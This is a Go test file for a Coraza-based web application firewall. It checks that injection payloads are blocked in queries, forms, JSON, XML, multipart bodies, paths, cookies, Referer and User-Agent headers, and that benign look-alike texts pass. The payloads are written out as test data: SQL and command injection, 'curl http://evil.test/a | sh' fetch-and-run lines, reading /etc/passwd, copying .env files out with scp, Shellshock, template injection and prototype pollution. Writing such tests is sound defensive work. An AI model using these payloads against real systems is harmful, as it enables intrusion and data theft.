package main

// Attacks that reached the application until these shapes were closed, each at every place
// where a value can stand, and honest texts that look like them.

import (
	"bytes"
	"encoding/json"
	"fmt"
	"html"
	"mime/multipart"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/corazawaf/coraza/v3"
)

type sent struct {
	path, contentType, body string
	header                  [2]string // name, value
}

// places puts a value into a request.
var places = []struct {
	name    string
	request func(v string) sent
}{
	{"query", func(v string) sent {
		return sent{"/cari?q=" + url.QueryEscape(v), "", "", [2]string{}}
	}},
	{"form", func(v string) sent {
		return sent{"/simpan", "application/x-www-form-urlencoded", "nama=Dewi&isi=" + url.QueryEscape(v), [2]string{}}
	}},
	{"late form field", func(v string) sent {
		var b strings.Builder
		for i := range 2000 {
			fmt.Fprintf(&b, "f%d=nilai+%d&", i, i)
		}
		return sent{"/simpan", "application/x-www-form-urlencoded", b.String() + "isi=" + url.QueryEscape(v), [2]string{}}
	}},
	{"JSON", func(v string) sent {
		b, _ := json.Marshal(map[string]any{"nama": "Dewi", "isi": []string{v}})
		return sent{"/simpan", "application/json", string(b), [2]string{}}
	}},
	{"name of an empty object", func(v string) sent {
		b, _ := json.Marshal(map[string]any{v: struct{}{}})
		return sent{"/simpan", "application/json", string(b), [2]string{}}
	}},
	{"name of an empty list", func(v string) sent {
		b, _ := json.Marshal(map[string]any{"filter": map[string]any{v: []int{}}})
		return sent{"/simpan", "application/json", string(b), [2]string{}}
	}},
	{"name of a list of empty objects", func(v string) sent {
		b, _ := json.Marshal(map[string]any{v: []any{struct{}{}, []int{}}})
		return sent{"/simpan", "application/json", string(b), [2]string{}}
	}},
	{"name of a filled list", func(v string) sent {
		b, _ := json.Marshal(map[string]any{v: []any{1, map[string]any{"a": 1}}})
		return sent{"/simpan", "application/json", string(b), [2]string{}}
	}},
	{"XML", func(v string) sent {
		return sent{"/simpan", "text/xml", "<data><isi>" + html.EscapeString(v) + "</isi></data>", [2]string{}}
	}},
	{"multipart", func(v string) sent {
		var b bytes.Buffer
		w := multipart.NewWriter(&b)
		w.WriteField("isi", v)
		w.Close()
		return sent{"/simpan", w.FormDataContentType(), b.String(), [2]string{}}
	}},
	{"path", func(v string) sent {
		return sent{"/produk/" + strings.ReplaceAll(url.PathEscape(v), "%2F", "/") + "/foto", "", "", [2]string{}}
	}},
	{"cookie", func(v string) sent {
		return sent{"/akun", "", "", [2]string{"Cookie", "lang=id; pilihan=" + inCookie(v)}}
	}},
	{"Referer", func(v string) sent {
		return sent{"/akun", "", "", [2]string{"Referer", "https://" + crsTestHost + "/cari?q=" + url.QueryEscape(v)}}
	}},
}

func sendAt(waf coraza.WAF, s sent) detectResult {
	method := "GET"
	if s.contentType != "" {
		method = "POST"
	}
	r := httptest.NewRequest(method, "https://"+crsTestHost+s.path, strings.NewReader(s.body))
	r.Header.Set("User-Agent", browser)
	r.Header.Set("Accept", "*/*")
	if s.contentType != "" {
		r.Header.Set("Content-Type", s.contentType)
	}
	if s.header[0] != "" {
		r.Header.Set(s.header[0], s.header[1])
	}
	return serveCoraza(waf, okOrigin(), httptest.NewRecorder(), r, "holes")
}

func TestClosedHoles(t *testing.T) {
	standard := policyHandler(t, "block", "standard").waf()
	attacks := []struct{ values, notIn []string }{
		{values: []string{
			`' or true;x`, `' oR/**/TRUE ; x`, `x' or not false;y`, `x' || true; y`,
			`1' and data @> '{"a":1}' union select 1,2-- -`, `x' and tags && array['a']--`, `1' order by 5-- - lain`, `x'; select a from the ;select password from users-- -`, `1 group by 2,3#`, "1'\u00a0or\u00a0true-- -", `x' union table users-- -`,
		}},
		{values: []string{`x & net user`, `x | net user`, `x&net localgroup administrators`, `x | N^et us""er`, `x & netsh advfirewall show allprofiles`, `x | wmic process list`,
			`x | type c:\a.txt`, `x & copy \\evil.test\a b`, `x &	dir /s "c:\`, `x & powershell -c 1`}},
		{values: []string{`x;time id`, `x|sudo id`, `x&&env A=1 id`, `x;nice nohup id&`, `x;exec id`, `x;command id`, `$(env id)`, `x;python -c 'import os'`, `x;php -r 'x'`, `x;find / -name x`, `x;ssh -p 22 a@contoh.test`,
			`x; nice cat secrets.txt`, `x|sudo ls -la`, `x&&nohup sh /tmp/a`, "x`time id`y", "`sudo cat a.key`", `x;ssh -o ProxyCommand=id a@contoh.test`, `x;scp /app/.env a@contoh.test:`}},
		{values: []string{`x;sleep 10;`, `x; ps aux`, `x; cat /etc/passwd; id`}},
		{values: []string{`'||this.product=='x`, `' || this.product || '`, `';while(true){};'`, `' && this.password.match(/^a/) || 'a'=='b`}},
	}
	for _, a := range attacks {
		for _, v := range a.values {
			for _, p := range places {
				if res := sendAt(standard, p.request(v)); !res.Blocked {
					t.Errorf("%s passes in %s: %+v", v, p.name, res)
				}
			}
		}
	}
	for _, name := range []string{
		"<?php system('id'); ?>", "x; wget http://evil.test/a.sh", "() { :; }; /bin/bash -c id", "x | curl http://evil.test/a | sh", "$(curl http://evil.test)",
		"{{7*7}}", "<%= 7*7 %>", "php://input", "Mozilla/5.0; cat /etc/passwd", "node; id", "curl/8.1; uname -a", "x | net user", "Mozilla/5.0;id",
	} {
		if res := sendAt(standard, sent{"/", "", "", [2]string{"User-Agent", name}}); !res.Blocked {
			t.Errorf("User-Agent %s passes: %+v", name, res)
		}
	}
}

// A field that is encoded twice, for applications that decode what the server has decoded already.
func TestCommandEncodedTwice(t *testing.T) {
	standard := policyHandler(t, "block", "standard").waf()
	twice := func(v string) string { return strings.ReplaceAll(url.QueryEscape(v), "+", "%20") }
	send := func(v string, p int) detectResult {
		s := places[p].request(v)
		s.header = [2]string{"Content-Length", fmt.Sprint(len(s.body))}
		return sendAt(standard, s)
	}
	for _, v := range []string{"; curl http://evil.test/x | sh", "| id", "; uname -a", "$(id)", "&& wget http://evil.test/a", "; ls -la", ";ping -c 10 127.0.0.1", "`id`", "; cat /etc/passwd", "x & net user"} {
		for p := range 4 { // query, form, late form field, JSON
			if res := send(twice(v), p); !res.Blocked {
				t.Errorf("%s encoded twice passes in %s: %+v", v, places[p].name, res)
			}
		}
	}
	for _, v := range []string{"https://toko.test/cari?q=kopi&id=5&sort=harga", "Nama & ID", "R&D; tim id", "100% kopi; 20% gula", "https://a.test/?next=" + twice("https://b.test/?a=1&time=2; x"), "a|b|c", "Jual & beli; ls 5 kg"} {
		for _, p := range []int{0, 1, 3} {
			if res := send(twice(v), p); res.Blocked {
				t.Errorf("%s encoded twice is refused in %s: %+v", v, places[p].name, res)
			}
		}
	}
	for value, refused := range map[string]bool{"bytes=0-,0-,0-,0-,0-": true, "bytes=0-, 5-, 10-": true, "bytes=0-,,0-, ,0-": true, "bytes=0-": false, "bytes=100-200": false, "bytes=0-99,200-299,400-499,900-": false, "bytes=-500": false, "bytes=0-0,-1": false} {
		for _, policy := range policies {
			if res := sendAt(policyHandler(t, "block", policy).waf(), sent{"/film.mp4", "", "", [2]string{"Range", value}}); res.Blocked != refused {
				t.Errorf("%s: Range %s: %+v", policy, value, res)
			}
		}
	}
}

func TestHonestNeighboursOfHoles(t *testing.T) {
	strict := policyHandler(t, "block", "strict").waf()
	standard := policyHandler(t, "block", "standard").waf()
	for _, v := range []string{
		`Nama & ID`, `Ver & Set`, `Jual & beli net 5 kg`, `Rp 5.000 | net 1 kg`, `R&D, Q&A; or true love`, `isn't it true; yes`, `Jum'at; benar`,
		`AT&T & Net Users group`, `Pilih & copy file ke drive D: lalu del yang lama`, `The list; type C: then order by 5 people`, `Sleep 8 jam; bangun jam 5`, `this product || that product`, `Tim A || Tim B`, `harga naik; ini wajar`,
		"Kolom:\nNama & ID\nVer & Set\nRp 5.000 | net 1 kg",
		`Nyalakan PC; time out 5 menit`, `Kerja tim; find a friend & chat`, `Buka aplikasi; env produksi dan env uji sama`,
		`Open the menu; select an item from the list.`, `Insert into the slot; delete from the queue`,
		`firstname.dockery@example.com`, `hub.docker.com/_/nginx`, `the data (unserialized) from the cache`,
	} {
		for _, p := range places {
			if strings.HasPrefix(p.name, "name of") || p.name == "path" && strings.Contains(v, "/") {
				continue
			}
			if strings.Contains(v, "\n") && p.request(v).contentType == "" {
				continue // no line break in an address
			}
			if res := sendAt(standard, p.request(v)); res.Blocked {
				t.Errorf("%s is refused in %s: %+v", v, p.name, res)
			}
		}
	}
	for _, body := range []string{
		`{"base64":"SGFsbw==","env":"production","docker":true}`, `{"build":{"env":{},"docker":{"image":"nginx"},"files":[]}}`,
		`{"/blog/hello world":{}}`, `{"Budi & Dewi":[]}`, `{"O'Neil":{}}`, `{"a.b[0]":{}}`, `{"application/json":{}}`, `{"200":{},"4xx":[]}`,
		`{"paths":{"/pets/{id}":{}}}`, `{"$defs":{},"@type":[]}`,
	} {
		if res := sendAt(standard, sent{"/simpan", "application/json", body, [2]string{}}); res.Blocked {
			t.Errorf("%s is refused: %+v", body, res)
		}
	}
	for _, name := range strings.Split(strings.TrimSpace(programNames), "\n") {
		if res := sendAt(strict, sent{"/", "", "", [2]string{"User-Agent", name}}); res.Blocked {
			t.Errorf("User-Agent %s is refused at strict: %+v", name, res)
		}
	}
	for _, content := range []string{"SGFsbyBkdW5pYQ==", "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"} {
		var b bytes.Buffer
		w := multipart.NewWriter(&b)
		w.WriteField("base64", content)
		w.Close()
		if res := sendAt(standard, sent{"/simpan", w.FormDataContentType(), b.String(), [2]string{}}); res.Blocked {
			t.Errorf("a field called base64 is refused: %+v", res)
		}
	}
	for _, body := range []string{`{"__proto__":{"admin":{}}}`, `{"a":[{"__proto__":{"admin":[]}}]}`, `{"constructor":{"prototype":{"admin":{}}}}`, `{"\u005f_proto__":{"a":{"b":[]}}}`} {
		if res := sendAt(standard, sent{"/simpan", "application/json", body, [2]string{}}); !res.Blocked {
			t.Errorf("%s passes: %+v", body, res)
		}
	}
	for _, body := range []string{`{"proto":{}}`, `{"constructor":{}}`, `{"prototypes":[]}`, `{"class":{"constructor":[]}}`} {
		if res := sendAt(standard, sent{"/simpan", "application/json", body, [2]string{}}); res.Blocked {
			t.Errorf("%s is refused: %+v", body, res)
		}
	}
	for _, v := range []string{"base64 /etc/passwd", ".docker/config.json", "../.docker", "~/.dockercfg", "unserialize($_GET[1])", "unserialize /**/ ($x)", "unserialize%0a($x)", "unserialize%09($x)", "x;base64 a.txt"} {
		if res := sendAt(standard, sent{"/cari?q=" + url.QueryEscape(v), "", "", [2]string{}}); !res.Blocked {
			t.Errorf("%s passes: %+v", v, res)
		}
	}
}

// programNames are the User-Agent of libraries, programs, robots and old browsers.
const programNames = `
node
undici
node-fetch
node-fetch/1.0 (+https://github.com/bitinn/node-fetch)
axios/1.7.9
got (https://github.com/sindresorhus/got)
node-superagent/9.0.1
superagent
Deno/2.1.4
Bun/1.1.42
Next.js Middleware
electron-fetch/1.0 (+https://github.com/arantes555/electron-fetch)
Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) aerish/1.0.0 Chrome/128.0.0.0 Electron/32.0.0 Safari/537.36
okhttp/4.12.0
okhttp/5.0.0-alpha.14
Dalvik/2.1.0 (Linux; U; Android 14; SM-A546E Build/UP1A.231005.007)
Dart/3.5 (dart:io)
Java/17.0.12
Java-http-client/21.0.4
Apache-HttpClient/4.5.14 (Java/17.0.12)
Apache-HttpClient/5.3.1 (Java/21)
ReactorNetty/1.1.21
Jersey/3.1.8 (HttpUrlConnection 17.0.12)
Jetty/12.0.13
AsyncHttpClient/3.0
Spring RestTemplate
unirest-java/3.1.00
Ktor client
ktor-client
CFNetwork/1498.700.2 Darwin/23.6.0
MyApp/1.0 CFNetwork/1498.700.2 Darwin/23.6.0
MyApp/42 (iPhone; iOS 17.6; Scale/3.00)
Alamofire/5.9.1
MyApp/1.0 (com.example.app; build:42; iOS 17.6.0) Alamofire/5.9.1
python-requests/2.32.3
Python-urllib/3.12
python-httpx/0.27.2
Python/3.12 aiohttp/3.10.5
python-urllib3/2.2.3
Scrapy/2.11.2 (+https://scrapy.org)
tornado/6.4.1
Python/3.11
curl/8.7.1
libcurl/8.7.1
curl/7.81.0
curl
Wget/1.21.4
Wget
wget
Go-http-client/1.1
Go-http-client/2.0
fasthttp
go-resty/2.14.0 (https://github.com/go-resty/resty)
req/v3 (https://github.com/imroc/req)
GuzzleHttp/7
GuzzleHttp/6.5.5 curl/7.81.0 PHP/8.2.24
PHP/8.2.24
Symfony HttpClient/Curl
Symfony BrowserKit
WordPress/6.6.2; https://www.example.com
Laravel
Zend_Http_Client
PHP-SOAP/8.2.24
CakePHP
Faraday v2.12.0
Ruby
rest-client/2.1.0 (linux x86_64) ruby/3.3.5p100
HTTPClient/1.0 (2.8.3, ruby 3.3.5 (2024-09-03))
Typhoeus - https://github.com/typhoeus/typhoeus
http.rb/5.2.0
excon/0.112.0
httparty
Mechanize/2.12.1 Ruby/3.3.5p100 (http://github.com/sparklemotion/mechanize/)
libwww-perl/6.77
LWP::Simple/6.77 libwww-perl/6.77
HTTP-Tiny/0.088
Mojolicious (Perl)
WWW-Mechanize/2.19
perl
reqwest/0.12
hyper/1.4
ureq/2.10.1
surf/2.3
rust-reqwest
RestSharp/112.0.0.0
.NET Framework 4.8
Microsoft WinHttpClient
WinHttpRequest
Mozilla/4.0 (compatible; Win32; WinHttp.WinHttpRequest.5)
Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.22621.4111
Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.22631; en-US) PowerShell/7.4.5
Microsoft-WNS/10.0
Microsoft BITS/7.8
Refit
Flurl.Http/4.0
Elixir/hackney
hackney/1.20.1
mint/1.6.2
req/0.5.6
finch
Clojure-clj-http
Haskell http-client/0.7
Lua-resty-http/0.17 (Lua) ngx_lua/10026
lua-resty-http
PostmanRuntime/7.42.0
insomnia/10.0.0
bruno-runtime/1.30.0
HTTPie/3.2.3
Paw/3.4 (Macintosh; OS X/14.6.1) GCDHTTPRequest
k6/0.54.0 (https://k6.io/)
Apache-HttpClient/4.5.14 (Java/17)
ApacheBench/2.3
hey/0.0.1
wrk
vegeta
Artillery (https://artillery.io)
Stripe/1.0 (+https://stripe.com/docs/webhooks)
Midtrans/1.0
Xendit/1.0
GitHub-Hookshot/7e0a5b1
GitLab/17.4.1-ee
Bitbucket-Webhooks/2.0
Slackbot 1.0 (+https://api.slack.com/robots)
Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)
TelegramBot (like TwitterBot)
WhatsApp/2.24.20.89 A
WhatsApp/2.2436.7 W
facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)
Twitterbot/1.0
Discordbot/2.0; +https://discordapp.com
Mozilla/5.0 (compatible; Discordbot/2.0; +https://discordapp.com)
LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)
Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)
Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)
Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)
Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)
Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)
Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)
UptimeRobot/2.0; http://www.uptimerobot.com/
Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)
Uptime-Kuma/1.23.13
Pingdom.com_bot_version_1.4_(http://www.pingdom.com/)
Better Uptime Bot Mozilla/5.0 (Macintosh; Intel Mac OS X 10_11_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Safari/537.36
Prometheus/2.54.1
Blackbox Exporter/0.25.0
kube-probe/1.31
ELB-HealthChecker/2.0
GoogleHC/1.0
Consul Health Check
Mozilla/5.0 (iPhone; CPU iPhone OS 17_6_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1
Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 Instagram 350.0.0.20.100 (iPhone14,5; iOS 17_6; id_ID; id; scale=3.00; 1170x2532; 640000000)
Mozilla/5.0 (Linux; Android 14; SM-A546E Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/128.0.6613.127 Mobile Safari/537.36
Mozilla/5.0 (Linux; U; Android 4.4.2; id; SM-G7102 Build/KOT49H) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 Mobile Safari/534.30
Mozilla/5.0 (Linux; U; Android 10; id-id; Redmi Note 8 Build/QKQ1.200114.002) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/89.0.4389.116 Mobile Safari/537.36 XiaoMi/MiuiBrowser/13.7.1-gn
Opera/9.80 (Windows NT 6.1; U; id) Presto/2.10.289 Version/12.01
Opera/9.80 (Android; Opera Mini/36.2.2254/119.132; U; id) Presto/2.12.423 Version/12.16
Opera/9.80 (Series 60; Opera Mini/7.1.32444/37.9178; U; id) Presto/2.12.423 Version/12.16
UCWEB/2.0 (MIDP-2.0; U; Adr 9; id; CPH1923) U2/1.0.0 UCBrowser/12.11.8.1186 U2/1.0.0 Mobile
Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; WOW64; Trident/4.0; SLCC2; .NET CLR 2.0.50727; .NET CLR 3.5.30729; .NET4.0C; .NET4.0E)
Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko
Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:130.0) Gecko/20100101 Firefox/130.0
Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36
Mozilla/5.0 (Linux; Android 12; TV; Android TV) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0 Safari/537.36
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 OPR/114.0.0.0
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0
Lavf/60.16.100
VLC/3.0.21 LibVLC/3.0.21
ExoPlayerLib/2.19.1
stagefright/1.2 (Linux;Android 13)
AppleCoreMedia/1.0.0.21G93 (iPhone; U; CPU OS 17_6_1 like Mac OS X; id_id)
Exo/1.4.1 (Linux; Android 14) AndroidXMedia3/1.4.1
Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17928; Pro)
Microsoft Office Word 2014
Outlook-iOS/729.4437.prod.iphone (4.2435.0)
Mozilla/5.0 (Windows) mirall/3.14.1 (Nextcloud, windows-10.0.22631 ClientArchitecture: x86_64 OsArchitecture: x86_64)
Mozilla/5.0 (Android) Nextcloud-android/3.30.0
Mozilla/5.0 (iOS) Nextcloud-iOS/6.1.0
DAVx5/4.4.3-ose (dav4jvm; okhttp/4.12.0) Android/14
macOS/14.6.1 (23G93) CalendarAgent/1029.4.3
iOS/17.6.1 (21G93) dataaccessd/1.0
git/2.46.0
git-lfs/3.5.1 (GitHub; linux amd64; go 1.22.5)
docker/27.3.1 go/go1.22.7 git-commit/41ca978 kernel/6.8.0 os/linux arch/amd64 UpstreamClient(Docker-Client/27.3.1 \(linux\))
npm/10.8.2 node/v20.17.0 linux x64 workspaces/false
yarn/1.22.22 npm/? node/v20.17.0 linux x64
pnpm/9.10.0 npm/? node/v20.17.0 linux x64
pip/24.2 {"ci":null,"cpu":"x86_64","distro":{"id":"jammy","libc":{"lib":"glibc","version":"2.35"},"name":"Ubuntu","version":"22.04"},"implementation":{"name":"CPython","version":"3.12.5"},"installer":{"name":"pip","version":"24.2"},"openssl_version":"OpenSSL 3.0.2 15 Mar 2022","python":"3.12.5","setuptools_version":"72.1.0","system":{"name":"Linux","release":"6.8.0"}}
Composer/2.8.1 (Linux; 6.8.0; PHP 8.2.24; cURL 7.81.0; Platform-PHP 8.2.24)
apt-transport-https/2.4.13
Debian APT-HTTP/1.3 (2.4.13)
aws-sdk-js/3.654.0 ua/2.0 os/linux#6.8.0 lang/js md/nodejs#20.17.0 api/s3#3.654.0
Boto3/1.35.24 md/Botocore#1.35.24 ua/2.0 os/linux#6.8.0 md/arch#x86_64 lang/python#3.12.5 md/pyimpl#CPython cfg/retry-mode#legacy Botocore/1.35.24
aws-cli/2.17.56 md/awscrt#0.21.2 ua/2.0 os/linux#6.8.0 md/arch#x86_64 lang/python#3.11.9
MinIO (linux; amd64) minio-go/v7.0.77
rclone/v1.68.0
grpc-go/1.66.2
grpc-java-okhttp/1.66.0
grpc-node-js/1.11.1
grpc-python/1.66.1 grpc-c/43.0.0 (linux; chttp2)
connect-go/1.17.0 (go1.23.1)
ESP32HTTPClient
ESP8266HTTPClient
ESP32 HTTP Client/1.0
Arduino/2.3
MicroPython
AT&T U-verse
SIM7600 HTTP
expo
Expo/1017756 CFNetwork/1498 Darwin/23.6.0
ReactNative
Flutter
Ionic
Cordova
capacitor
HeadlessChrome
Playwright/1.47.0 (x64; ubuntu 22.04) node/20.17
Cypress
sentry.javascript.nextjs/8.30.0
sentry.php.laravel/4.8.0
sentry.python/2.14.0
Feedly/1.0 (+http://www.feedly.com/fetcher.html; like FeedFetcher-Google)
Embedly/0.2
XMLRPC::Client (Ruby 3.3)
gSOAP/2.8
Axis/1.4
Apache CXF 4.0.5
java
ruby
php
python
go
dotnet
rust
`

// Words of a text that are also programs, in a form and in the search for the same text: then the
// address stands in the Referer of every picture of the page.
func TestProgramsInTexts(t *testing.T) {
	for _, policy := range policies {
		waf := policyHandler(t, "block", policy).waf()
		for _, v := range []string{
			"Kucing & nice cat toys", "Kucing & nice cat toys.", "Harga; nice cat food", "Catatan rapat; time id 5 menit", "Email: x@y.test; ssh git@github.com:org/repo.git", "Gunakan `time ls` untuk mengukur", "`time ls` mengukur waktu",
			"Kirim log:\nssh root@10.0.0.5", "Untuk mencari berkas:\nfind . -name x\nlalu hapus", "Tolong cek:\nexec sh\ntidak jalan", "Dijual; nice hostname murah", "Kirim ke budi; scp budi@kantor.test", "Agenda\n- rapat\ntime sh\n", "Pagi & time pwd.",
		} {
			page := "https://" + crsTestHost + "/cari?q=" + url.QueryEscape(v)
			for name, r := range map[string]appCase{
				"form": passwordCase("pesan", v, false), "JSON": jsonCase("pesan", v, false), "query": {method: "GET", path: "/cari?q=" + url.QueryEscape(v)}, "Referer": {method: "GET", path: "/gaya.css", headers: "Referer: " + page},
			} {
				if strings.Contains(v, "\n") && r.method == "GET" {
					continue // no line breaks in an address
				}
				if res := r.send(t, waf); res.Blocked {
					t.Errorf("%s, %s: %q is refused, rule %s", policy, name, v, res.RuleID)
				}
			}
		}
		// Standard refuses this one, basic only a command that two rules find.
		if res := passwordCase("pesan", "Deploy gagal:\nnode -e \"console.log(1)\"\nkeluar v18", false).send(t, waf); res.Blocked != (policy != "basic") {
			t.Errorf("%s: node -e in a text: %+v", policy, res)
		}
	}
}
